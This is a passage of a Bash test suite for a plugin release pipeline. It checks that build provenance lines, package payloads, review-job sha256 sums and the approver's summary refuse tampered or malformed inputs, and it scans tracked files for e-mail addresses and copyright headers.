gitq -C "$T/fresh" commit -qm submodule
v_sub=$(git -C "$T/fresh" rev-parse HEAD)
rm -rf "$T/src"
expect_eq "plugin-source: a submodule entry is refused" "$(ps "$T/fresh" "$v_sub" os-vendor "$T/src" 2>&1 >/dev/null)" \
	"plugin-source.sh: vendor/v/sub: a commit of mode 160000 is not supported"
rm -rf "$T/src"
expect_eq "plugin-source: a path outside the directory is refused" "$(ps "$T/fresh" "$v_sub" os-file "$T/src" 2>&1 >/dev/null)" \
	"plugin-source.sh: vendor/vfile is not under vendor/vfile"
rm -rf "$T/src"
expect_eq "plugin-source: a commit without the directory is refused" "$(ps "$T/fresh" "$v_sub" os-none "$T/src" 2>&1 >/dev/null)" \
	"plugin-source.sh: the commit $v_sub has no vendor/none"
conf 'os-alpha   Org/plugins br-alpha net/alpha yes' 'os-vendor  .           main     vendor/v  yes'

# --- provenance.sh: the release notes' lines, from trusted inputs --------------------------------
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7'
# pv <dir> <package> <commit>: provenance.sh in <dir> on $od into $T/rev, the upstream PHP and
# Python from PV_PHP and PV_PY (default 85 and 313)
pv() {
	(cd "$1" && ghenv env COMMIT="$3" \
		UPSTREAM_PHP="${PV_PHP-85}" UPSTREAM_PYTHON="${PV_PY-313}" GITHUB_REPOSITORY=Org/repo \
		bash "$S/provenance.sh" "$2" "$od" "$T/rev")
}
# pvwith <VAR=value> <pv arguments>: pv with PV_PHP or PV_PY set so
pvwith() {
	local "$1"
	pv "${@:2}"
}
# a plugin: both lines are composed from packages.conf, the approved commit and repo.conf's pin; the VM's
# line is read only to check that it is that line, and nothing is ever taken from it
palpha=$(printf 'Built from Org/plugins, net/alpha, commit %s, in opnsense/plugins %s.' "$c_one" "$pin")
odset && printf '%s\n' "$palpha" >"$od/source"
rm -rf "$T/rev"
pv "$T" os-alpha "$c_one" >/dev/null 2>&1 || bad "provenance: a plugin exited non-zero"
expect_eq "provenance: a plugin's source line from packages.conf and the commit" "$(cat "$T/rev/source")" \
	"$palpha"
expect_eq "provenance: ABI and series from repo.conf, PHP and Python from upstream.sh, FreeBSD as the VM reported it" \
	"$(cat "$T/rev/build")" $'abi: FreeBSD:15:amd64\nseries: 26.7\nfreebsd: 15.1-RELEASE-p3 (reported by the build VM)\nphp: 85\npython: 313'
expect_eq "provenance: review/ holds the two files" "$(names "$T/rev")" "build source "
expect_fail "provenance: review/ exists already" pv "$T" os-alpha "$c_one"
# the VM's build lines must agree with repo.conf and with upstream.sh run again
for v in 'abi: FreeBSD:16:amd64' 'series: 27.1'; do
	odset && sed -i.bak "s/^${v%%:*}: .*/$v/" "$od/build" && rm "$od/build.bak"
	rm -rf "$T/rev"
	expect_fail "provenance: the VM built for another ${v%%:*}" pv "$T" os-alpha "$c_one"
done
odset
for v in PV_PHP=84 PV_PY=312 PV_PHP= PV_PY=; do
	rm -rf "$T/rev"
	expect_fail "provenance: upstream.sh now says otherwise ($v)" pvwith "$v" "$T" os-alpha "$c_one"
done
rm -rf "$T/rev"
expect_fail "provenance: an abbreviated commit" pv "$T" os-alpha "${c_one:0:9}"
odset && touch "$od/extra"
rm -rf "$T/rev"
expect_fail "provenance: not a build" pv "$T" os-alpha "$c_one"
odset && sed -i.bak 's/^abi: .*/abi: FreeBSD:16:amd64/' "$od/build" && rm "$od/build.bak"
rm -rf "$T/rev"
err=$(pv "$T" os-alpha "$c_one" 2>&1 >/dev/null)
expect_eq "provenance: a refusal is one line of its own" "$(wc -l <<<"$err" | tr -d ' ') ${err:0:14}" "1 provenance.sh:"
# the VM's line must be the composed one: another framework (40 hex digits or short), the old
# LegoTypes/plugins master shape, a branch, MK_FROM=upstream's line, another commit or directory
other40=$(printf 'e%.0s' {1..40})
for bad_line in "${palpha/$pin/$other40}" "${palpha/$pin/${pin:0:9}}" "${palpha/$pin/}" \
	"Built from Org/plugins, net/alpha, commit $c_one, in LegoTypes/plugins master $pin." \
	"Built from Org/plugins, branch br-alpha, commit $c_one." \
	"Built from Org/plugins, net/alpha, commit $c_one, in opnsense/plugins master $pin (MK_FROM=upstream)." \
	"${palpha/$c_one/$c_three}" "${palpha/net\/alpha/net\/beta}" "${palpha/Org\/plugins/Other\/plugins}" \
	"$palpha " "Built from somewhere else entirely."; do
	odset && printf '%s\n' "$bad_line" >"$od/source"
	rm -rf "$T/rev"
	expect_fail "provenance: a plugin refuses the VM's line [${bad_line:0:70}]" pv "$T" os-alpha "$c_one"
done
odset && printf '%s\n' "${palpha/$pin/$other40}" >"$od/source"
rm -rf "$T/rev"
err=$(pv "$T" os-alpha "$c_one" 2>&1 >/dev/null)
expect_eq "provenance: a plugin's other-framework refusal is one line, quoting the VM's line" \
	"$(wc -l <<<"$err" | tr -d ' ') ${err:0:14} $(grep -c "$other40" <<<"$err")" "1 provenance.sh: 1"
expect_eq "provenance: a refused plugin leaves no review/" "$(exists "$T/rev")" no
# this repository's package: the last change to its directory from this checkout, the framework at the pin
freshrepo
vline() { printf 'Built from Org/repo, vendor/v, commit %s (workflow run at %s), in opnsense/plugins %s.' "$@"; }
vgood=$(vline "$v_changed" "$v_head" "$pin")
odset os-vendor && printf '%s\n' "$vgood" >"$od/source"
rm -rf "$T/rev"
pv "$T/fresh" os-vendor "$v_head" >/dev/null 2>&1 || bad "provenance: this repository's package exited non-zero"
expect_eq "provenance: this repository's source line: this checkout's last change, the commit, the pin" \
	"$(cat "$T/rev/source" 2>/dev/null)" "$vgood"
for bad_line in "$(vline "$v_changed" "$v_head" "$other40")" "$(vline "$v_changed" "$v_head" "${pin:0:9}")" \
	"$(vline "$v_changed" "$v_head" "")" "$(vline "$v_head" "$v_head" "$pin")" "$(vline "$v_changed" "$v_changed" "$pin")" \
	"Built from Org/repo, vendor/v, commit $v_changed (workflow run at $v_head), in LegoTypes/plugins master $pin." \
	"Built from Org/repo, vendor/v, commit $v_changed (workflow run at $v_head), in opnsense/plugins master $pin (MK_FROM=upstream)." \
	"Built from Other/repo, vendor/v, commit $v_changed (workflow run at $v_head), in opnsense/plugins $pin." \
	"Built from Org/repo, vendor/w, commit $v_changed (workflow run at $v_head), in opnsense/plugins $pin." \
	"Built from Org/repo, vendor/v, in opnsense/plugins $pin." "$vgood "; do
	odset os-vendor && printf '%s\n' "$bad_line" >"$od/source"
	rm -rf "$T/rev"
	expect_fail "provenance: this repository's package refuses the VM's line [${bad_line:0:60}...${bad_line: -50}]" pv "$T/fresh" os-vendor "$v_head"
done
odset os-vendor && printf '%s\n' "$(vline "$v_changed" "$v_head" "$other40")" >"$od/source"
err=$(pv "$T/fresh" os-vendor "$v_head" 2>&1 >/dev/null)
expect_eq "provenance: this repository's other-framework refusal is one line" "$(wc -l <<<"$err" | tr -d ' ') ${err:0:14}" "1 provenance.sh:"
odset os-vendor && printf '%s\n' "$vgood" >"$od/source"
rm -rf "$T/rev"
err=$(pv "$T/fresh" os-vendor "$v_changed" 2>&1 >/dev/null)
expect_eq "provenance: this checkout is not at the commit: that guard's own message" \
	"$(wc -l <<<"$err" | tr -d ' ') $(grep -c "this checkout is at $v_head, not the approved $v_changed" <<<"$err")" "1 1"
# a real shallow clone: its last change to vendor/v would be its one commit, not the true one
rm -rf "$T/shallow"
gitq clone -q --depth 1 "file://$T/fresh" "$T/shallow"
odset os-vendor && printf '%s\n' "$vgood" >"$od/source"
rm -rf "$T/rev"
err=$(pv "$T/shallow" os-vendor "$v_head" 2>&1 >/dev/null)
expect_eq "provenance: a --depth 1 clone is refused, one line" \
	"$(wc -l <<<"$err" | tr -d ' ') $(grep -c 'shallow checkout' <<<"$err")" "1 1"
expect_eq "provenance: a refused shallow clone leaves no review/" "$(exists "$T/rev")" no
# the VM's line is compared byte for byte: no trailing newline, a NUL
odset os-vendor && printf '%s' "$vgood" >"$od/source"
rm -rf "$T/rev"
expect_fail "provenance: the VM's line without its newline" pv "$T/fresh" os-vendor "$v_head"
odset os-vendor && printf '%s\0\n' "$vgood" >"$od/source"
rm -rf "$T/rev"
expect_fail "provenance: the VM's line with a NUL" pv "$T/fresh" os-vendor "$v_head"
odset && printf '%s' "$palpha" >"$od/source"
rm -rf "$T/rev"
expect_fail "provenance: a plugin's VM line without its newline" pv "$T" os-alpha "$c_one"
odset && printf '%s\0\n' "$palpha" >"$od/source"
rm -rf "$T/rev"
expect_fail "provenance: a plugin's VM line with a NUL" pv "$T" os-alpha "$c_one"
# a malformed FRAMEWORK is repo.sh's refusal, end to end
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7' 'FRAMEWORK=abc123'
odset && printf '%s\n' "$palpha" >"$od/source"
rm -rf "$T/rev"
err=$(pv "$T" os-alpha "$c_one" 2>&1 >/dev/null)
expect_eq "provenance: a malformed FRAMEWORK is repo.sh's refusal, one line" \
	"$(wc -l <<<"$err" | tr -d ' ') ${err:0:8}" "1 repo.sh:"
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7'

# --- payload.sh: verify-payload.sh on a build ---------------------------------------------
vreset
po="$T/po"
rm -rf "$po" && mkdir -p "$po"
cp "$vp/alpha.pkg" "$po/os-alpha-1.0.pkg"
printf 'Built from Org/plugins, net/alpha, commit %s, in opnsense/plugins %s.\n' "$commit" "$pin" >"$po/source"
printf 'abi: FreeBSD:15:amd64\nseries: 26.7\nfreebsd: 15.1-RELEASE-p3\nphp: 85\npython: 313\n' >"$po/build"
rc 'ABI=FreeBSD:15:amd64' 'SERIES=26.7' 'SERVE=FreeBSD:15:amd64/26.7'
pl() { COMMIT="${PCOMMIT-$commit}" bash "$S/payload.sh" os-alpha "$po" "$vp/net/alpha" "${PTREE-$vtree}"; }
expect_eq "payload.sh: verify-payload.sh's verdict, the version from the file name" "$(pl 2>&1 | head -1)" "payload: OK (8 files)"
mv "$po/os-alpha-1.0.pkg" "$po/os-alpha-1.1.pkg"
expect_fail "payload.sh: a file name with another version than the Makefile's" pl
mv "$po/os-alpha-1.1.pkg" "$po/os-alpha-1.0.pkg"
PCOMMIT=$other
expect_fail "payload.sh: another commit than the package's" pl
PCOMMIT=''
expect_fail "payload.sh: no commit" pl
unset PCOMMIT
PTREE=5f4e3d2c1b0a9f8e7d6c5b4a3f2e1d0c9b8a7f6e
expect_eq "payload.sh: another tree than the package's" "$(pl 2>&1)" \
	"verify-payload.sh: version file: product_fingerprint is $vhash:$vtreeid, expected $vhash:5f4e3d2c1"
PTREE=${vhash}
expect_eq "payload.sh: a tree that is not 40 hex digits" "$(pl 2>&1)" \
	"payload.sh: the tree must be COMMIT's root tree, 40 lower-case hex digits (plugin-source.sh)"
unset PTREE
expect_eq "payload.sh: usage, the tree required" "$(COMMIT=$commit bash "$S/payload.sh" os-alpha "$po" "$vp/net/alpha" 2>&1)" \
	"payload.sh: usage: payload.sh <package> <out dir> <plugin dir> <tree>"
touch "$po/extra"
expect_fail "payload.sh: not a build" pl
rm "$po/extra"

# --- review-sums.sh: the review job's sums, and the check sign and release run against them -------
rs() { bash "$root/scripts/review-sums.sh" "$@"; }
rv_="$T/rv"
# rsset: $od, a build of os-alpha, and $rv_, the review job's files for it; rsv, the sums print gives
rsset() {
	unset RS_MANIFEST
	odset
	rm -rf "$rv_" && mkdir -p "$rv_"
	printf 'Built from Org/plugins, net/alpha, commit %s, in opnsense/plugins %s.\n' "$commit" "$pin" >"$rv_/source"
	printf 'abi: FreeBSD:15:amd64\nseries: 26.7\nfreebsd: 15.1-RELEASE-p3 (reported by the build VM)\nphp: 85\npython: 313\n' >"$rv_/build"
	printf 'built os-alpha-1.0_1.pkg %s\ncarry FreeBSD:15:amd64/26.7 os-beta-1.0 %s immutable=no\ncommit %s\n' \
		"$(sum "$od/os-alpha-1.0_1.pkg")" "$(printf 'b%.0s' {1..64})" "$commit" >"$rv_/manifest"
	mapfile -t rsv < <(rs print os-alpha "$od" "$rv_" | cut -d= -f2)
}
# rsc: check against the sums print gave and $commit; RS_PKG, RS_MANIFEST, RS_SOURCE, RS_BUILD and
# RS_COMMIT replace one
rsc() {
	PKG_SHA256=${RS_PKG-${rsv[0]-}} MANIFEST_SHA256=${RS_MANIFEST-${rsv[1]-}} SOURCE_SHA256=${RS_SOURCE-${rsv[2]-}} \
		BUILD_SHA256=${RS_BUILD-${rsv[3]-}} COMMIT=${RS_COMMIT-$commit} rs check os-alpha "$od" "$rv_"
}
rscwith() {
	local "$1"
	rsc
}
# rsmanifest <built name> <built sum> <commit>: rewrite the manifest; its new sum is the expected one, so
# only the line check can refuse it
rsmanifest() {
	printf 'built %s %s\ncommit %s\n' "$1" "$2" "$3" >"$rv_/manifest"
	RS_MANIFEST=$(sum "$rv_/manifest")
}
rsset
expect_eq "review-sums: print names the four sums, each the file's sha256" "$(rs print os-alpha "$od" "$rv_")" \
	"pkg_sha256=$(sum "$od/os-alpha-1.0_1.pkg")
manifest_sha256=$(sum "$rv_/manifest")
source_sha256=$(sum "$rv_/source")
build_sha256=$(sum "$rv_/build")"
expect_eq "review-sums: check passes on the files print summed" "$(rsc >/dev/null 2>&1; echo "rc=$?")" "rc=0"
echo changed >>"$od/os-alpha-1.0_1.pkg"
expect_eq "review-sums: another package" "$(rsc 2>&1 >/dev/null)" "review-sums.sh: the package is not the one the review job showed"
for f in manifest source build; do
	rsset && echo changed >>"$rv_/$f"
	expect_eq "review-sums: another $f" "$(rsc 2>&1 >/dev/null)" "review-sums.sh: review/$f is not the one the review job wrote"
done
rsset && rsmanifest 'os-alpha-9.9.pkg::error::x' "$(sum "$od/os-alpha-1.0_1.pkg")" "$commit"
err=$(rsc 2>&1 >/dev/null)
expect_eq "review-sums: the manifest's built line names another file, and nothing of it is repeated" \
	"$err" "review-sums.sh: the manifest's built line is not this package and its sha256"
rsset && rsmanifest os-alpha-1.0_1.pkg "$(printf 'c%.0s' {1..64})" "$commit"
expect_fail "review-sums: the manifest's built line has another sha256" rsc
rsset && rsmanifest os-alpha-1.0_1.pkg "$(sum "$od/os-alpha-1.0_1.pkg")" "$other"
expect_eq "review-sums: the manifest's commit line is another commit" "$(rsc 2>&1 >/dev/null)" \
	"review-sums.sh: the manifest's commit line is not the approved commit"
rsset
expect_fail "review-sums: the approved commit is another than the manifest's" rscwith "RS_COMMIT=$other"
rsset && printf 'built os-alpha-1.0_1.pkg %s\nbuilt os-alpha-1.0_1.pkg %s\ncommit %s\n' "$(sum "$od/os-alpha-1.0_1.pkg")" \
	"$(sum "$od/os-alpha-1.0_1.pkg")" "$commit" >"$rv_/manifest" && RS_MANIFEST=$(sum "$rv_/manifest")
expect_fail "review-sums: two built lines" rsc
rsset
for v in RS_PKG= "RS_PKG=$(printf 'A%.0s' {1..64})" "RS_SOURCE=$(printf 'a%.0s' {1..63})" RS_BUILD=x; do
	expect_eq "review-sums: a missing or malformed sum (${v:0:20})" "$(rscwith "$v" 2>&1 >/dev/null)" \
		"review-sums.sh: the review job's sums are missing or not 64 lower-case hex digits"
done
expect_eq "review-sums: an abbreviated approved commit" "$(rscwith "RS_COMMIT=${commit:0:9}" 2>&1 >/dev/null)" \
	"review-sums.sh: COMMIT must be the approved commit, 40 lower-case hex digits"
rsset && touch "$rv_/extra"
expect_fail "review-sums: another file in review/" rsc
rsset && rm "$rv_/source" && ln -s build "$rv_/source"
expect_fail "review-sums: a symlink in review/" rsc
rsset && rm "$rv_/build"
expect_fail "review-sums: no build in review/" rsc
expect_fail "review-sums: print refuses an incomplete review/" rs print os-alpha "$od" "$rv_"
rsset && touch "$od/extra"
expect_fail "review-sums: print refuses an out/ that is not a build" rs print os-alpha "$od" "$rv_"
# a sha256 that is not 64 lower-case hex digits never reaches the job's outputs
mkdir -p "$T/badsha"
printf '%s\n' '#!/bin/sh' 'echo "ABC  $1"' >"$T/badsha/sha256sum"
chmod 755 "$T/badsha/sha256sum"
rsset
expect_eq "review-sums: print refuses a sum that is not 64 hex digits, and prints nothing" \
	"$(PATH="$T/badsha:$PATH" rs print os-alpha "$od" "$rv_" 2>/dev/null; echo "rc=$?")" "rc=1"
expect_fail "review-sums: usage" rs print os-alpha "$od"
expect_fail "review-sums: an unknown command" rs sum os-alpha "$od" "$rv_"

# --- summary.sh ---------------------------------------------------------------------------
conf 'os-alpha   Org/plugins br-alpha net/alpha yes'
reset_stub
so="$T/so" sr="$T/sr"
# soset [<vpkg filter>]: $so, a build of net/alpha as the review job downloads it (its source and
# build lines the VM's own), and $sr, the review job's source, build and manifest
# (with SMANUAL, net/alpha has that manual +POST_INSTALL)
soset() {
	vsrc || return
	[[ -z ${SMANUAL:-} ]] || printf '%s\n' "$SMANUAL" >"$vp/net/alpha/+POST_INSTALL"
	vstage && vpkg "$@"
	rm -rf "$so" "$sr" && mkdir -p "$so" "$sr"
	cp "$vp/alpha.pkg" "$so/os-alpha-1.0.pkg"
	printf 'Built from the VM, which no one reads.\n' >"$so/source"
	printf 'abi: FreeBSD:15:amd64\nseries: 26.7\nfreebsd: 15.1-RELEASE-p3\nphp: 85\npython: 313\n' >"$so/build"
	printf 'Built from Org/plugins, net/alpha, commit %s, in opnsense/plugins %s.\n' "$commit" "$pin" >"$sr/source"
	printf 'abi: FreeBSD:15:amd64\nseries: 26.7\nfreebsd: 15.1-RELEASE-p3 (reported by the build VM)\nphp: 85\npython: 313\n' >"$sr/build"
	printf 'built os-alpha-1.0.pkg %s\ncommit %s\n' "$(sum "$so/os-alpha-1.0.pkg")" "$commit" >"$sr/manifest"
}
sfw="framework: the pin $pin holds upstream master's Mk/, Keywords/, Templates/ and Scripts/ (master $upmaster)"
smr() {
	COMMIT="${SCOMMIT-$commit}" PLUGIN_DIR="$vp/net/alpha" PLUGIN_TREE="${STREE-$vtree}" FRAMEWORK_LINE="${SFW-$sfw}" \
		bash "$S/summary.sh" os-alpha "$so" "$sr"
}
# a manual post-install script holds backtick runs, one a line of its own, and a marker for "package text"
smanual=$'echo ``` and ```` PKGTEXT\n````\nexit 0'
sscripts=$(sj "post-install=$smanual"$'\n'"$(x_post $vA)"$'\n'"$(x_post $vB)" "pre-deinstall=$(sh_pre $vA)"$'\n'"$(sh_pre $vB)")
SMANUAL=$smanual soset --argjson s "$sscripts" '.scripts = $s'
s=$(smr 2>/dev/null) || bad "summary: exited non-zero"
o=$(outside <<<"$s")
expect_eq "summary: it opens by saying it is the one summary to read" "$(head -n 1 <<<"$s")" \
	"**Read this summary, under the review job, and no other. The build job writes none: any summary under the build job means its runner was tampered with, so reject the run (cancel it; do not approve).**"
expect_eq "summary: every fence closes" "$(grep -c UNCLOSED <<<"$o")" 0
expect_eq "summary: no package text outside a fence" \
	"$(grep -cE 'PKGTEXT|payload:|script |product_|/usr/local|abi:|Built from|built os-alpha|```' <<<"$o")" 0
expect_eq "summary: the payload passes" "$(grep -c '^### Payload check: passed$' <<<"$o")" 1
expect_eq "summary: the verdict, in a fence" \
	"$(grep -cxF 'payload: OK (8 files)' <<<"$s") $(grep -cxF 'scripts: derived from the source, identical (2)' <<<"$s")" "1 1"
expect_eq "summary: the scripts collapsed, as reference that needs no review" \
	"$(grep -cxF '<details><summary>The install scripts as pkg will run them, for reference only: derived from the source and identical, nothing in them to review</summary>' <<<"$o") $(grep -cx '</details>' <<<"$o")" "1 1"
expect_eq "summary: the approver is not asked to read the scripts" "$(grep -ciE 'read (the|its) install scripts|install scripts, as pkg will run them:' <<<"$o")" 0
expect_eq "summary: the decoded scripts, verbatim" "$(grep -cxF "$(printf '\techo ``` and ```` PKGTEXT')" <<<"$s")" 1
expect_eq "summary: a fence longer than the longest backtick run inside" "$(grep -cx '`````' <<<"$s")" 2
expect_eq "summary: the commit, outside a fence" "$(grep -c "\`$commit\`" <<<"$o")" 1
expect_eq "summary: the built file and its sha256" "$(grep -cx "sha256 $(sum "$so/os-alpha-1.0.pkg")" <<<"$s")" 1
expect_eq "summary: the manifest" "$(grep -cx "built os-alpha-1.0.pkg $(sum "$so/os-alpha-1.0.pkg")" <<<"$s")" 1
expect_eq "summary: the review job's source line" "$(grep -cxF "$(cat "$sr/source")" <<<"$s")" 1
expect_eq "summary: never the VM's" "$(grep -c 'Built from the VM' <<<"$s")" 0
expect_eq "summary: the version file" "$(grep -c '"product_version": "1.0"' <<<"$s")" 1
expect_eq "summary: the review job's build lines" "$(grep -cx 'freebsd: 15.1-RELEASE-p3 (reported by the build VM)' <<<"$s")" 1
expect_eq "summary: the framework check, its line in a fence" \
	"$(grep -cx '### Framework' <<<"$o") $(grep -cxF "$sfw" <<<"$s") $(grep -cF "$sfw" <<<"$o")" "1 1 0"
expect_eq "summary: the first release" "$(grep -c '^No earlier release of os-alpha: nothing to compare\.$' <<<"$o")" 1
# a newer build than a published one whose post-install script differs
vpkg
publish os-alpha-0.9 2026-01-01T00:00:00Z
cp "$vp/alpha.pkg" "$STUB/assets/os-alpha-0.9/os-alpha-0.9.pkg"
SMANUAL=$smanual soset --argjson s "$sscripts" '.scripts = $s'
s=$(smr 2>/dev/null) || bad "summary with a release: exited non-zero"
o=$(outside <<<"$s")
expect_eq "summary: compared with the newest release" "$(grep -c '^Material differences from the newest release:$' <<<"$o")" 1
expect_eq "summary: the newest release and the difference, in a fence" \
	"$(grep -cxE 'newest release: os-alpha-0\.9|script post-install: changed' <<<"$s") $(grep -cE 'os-alpha-0\.9|post-install' <<<"$o")" "2 0"
soset
s=$(smr 2>/dev/null) || bad "summary, same as the release: exited non-zero"
expect_eq "summary: no material difference" "$(grep -c '^No material differences from the newest release:$' <<<"$(outside <<<"$s")")" 1
# a failed payload check (a version file of its own, with a line of backticks): reported, fenced
soset
printf '````\n`````` PKGTEXT\n' >"$vu/opnsense/version/alpha"
vrepack
cp "$vp/alpha.pkg" "$so/os-alpha-1.0.pkg"
printf 'built os-alpha-1.0.pkg %s\ncommit %s\n' "$(sum "$so/os-alpha-1.0.pkg")" "$commit" >"$sr/manifest"
s=$(smr 2>/dev/null) || bad "summary, a failed payload check: exited non-zero"
o=$(outside <<<"$s")
expect_eq "summary: a failed payload check is reported" "$(grep -c '^### Payload check: FAILED$' <<<"$o")" 1
expect_eq "summary: the sign job will refuse it" "$(grep -c 'The sign job runs this check again and will refuse to sign this build\.' <<<"$o")" 1
expect_eq "summary: a failed check's text and the version file in fences" "$(grep -cE 'PKGTEXT|verify-payload|```|UNCLOSED' <<<"$o")" 0
expect_eq "summary: the version file verbatim" "$(grep -cx '`````` PKGTEXT' <<<"$s")" 1
# what summary.sh cannot report fails it, so no approval is asked for without it
soset
expect_eq "summary: a release asset that is not a package" \
	"$(printf 'junk\n' >"$STUB/assets/os-alpha-0.9/os-alpha-0.9.pkg"; smr >/dev/null 2>&1; echo "rc=$?")" "rc=1"
rm "$STUB/assets/os-alpha-0.9/os-alpha-0.9.pkg"
expect_fail "summary: a release asset that cannot be downloaded" smr
reset_stub
touch "$STUB/fail_list"
expect_fail "summary: releases that cannot be listed" smr
rm "$STUB/fail_list"
SCOMMIT=${commit:0:9}
expect_fail "summary: an abbreviated commit" smr
unset SCOMMIT
touch "$so/extra"
expect_fail "summary: not a build" smr
rm "$so/extra"
rm "$sr/manifest"
expect_fail "summary: no manifest from the review job" smr
soset && rm "$sr/source"
expect_fail "summary: no source line from the review job" smr
expect_fail "summary: usage" bash "$root/scripts/summary.sh" os-alpha "$so"
soset
SFW=''
expect_fail "summary: no framework line (the framework step did not pass)" smr
SFW="framework: upstream master $upmaster has moved Mk/ past the pin $pin; move FRAMEWORK first (README: The pinned framework)"
expect_fail "summary: a framework line that is a refusal" smr
SFW="$sfw
extra"
expect_fail "summary: a framework line with more after it" smr
unset SFW
STREE=''
expect_fail "summary: no tree" smr
unset STREE

# --- no e-mail address ----------------------------------------------------------------------------
# no tracked file holds an e-mail address but in a documentation domain (example.org, .com and .net, and the
# .example, .test and .invalid names) or the owner's GitHub no-reply address (vendor/legotypes's maintainer)
addresses() {
	grep -hoIE '[A-Za-z0-9._%+-]+@[A-Za-z0-9-]+(\.[A-Za-z0-9-]+)+' "$@" |
		grep -vE '@((.+\.)?example\.(org|com|net)|.+\.(example|test|invalid))$|^[0-9]+\+cayossarian@users\.noreply\.github\.com$' || true
}
mapfile -t tracked < <(git -C "$root" ls-files)
expect_eq "addresses: the tracked files are listed" "$((${#tracked[@]} > 50))" 1
expect_eq "addresses: none outside the documentation domains" "$(cd "$root" && addresses "${tracked[@]}")" ""
# (the addresses are put together at run time, so this file holds none)
at=@
printf 'a %s b\nc %s\nd %s\n' "maintainer${at}example-mail.net" "someone${at}example.net.invalid.org" "x${at}example.org" >"$T/mutant.txt"
expect_eq "addresses: the scan finds an address, and one that only starts like a documentation domain" \
	"$(addresses "$T/mutant.txt" | tr '\n' ' ')" "maintainer${at}example-mail.net someone${at}example.net.invalid.org "

# --- copyright headers ---------------------------------------------------------------
# every non-trivial file added since per-package publishing (6699843) carries the header as line 2,
# after the shebang; no header anywhere names anyone else
for f in scripts/carry-plan.sh scripts/manifest.sh scripts/out-dir.sh scripts/payload.sh scripts/pkg-tool.sh \
	scripts/plugin-source.sh scripts/provenance.sh scripts/review-sums.sh scripts/summary.sh scripts/ubuntu-apt.sh \
	scripts/verify-payload.sh scripts/stamp-check.sh scripts/canary-constants.sh scripts/framework-current.sh tests/stub-apt/apt-get; do
	expect_eq "$f: the copyright line after the shebang" "$(sed -n 2p "$root/$f")" "# Copyright (C) 2026 cayossarian"
done
expect_eq "every copyright header names cayossarian alone" \
	"$(grep -rhE '^(#| \*) *Copyright' "$root/scripts" "$root/tests" "$root/vendor" "$root/.github" | grep -vxE '(#| \*) Copyright \(C\) 2026 cayossarian')" ""

echo "passed $pass, failed $failed"
[[ $failed -eq 0 ]]
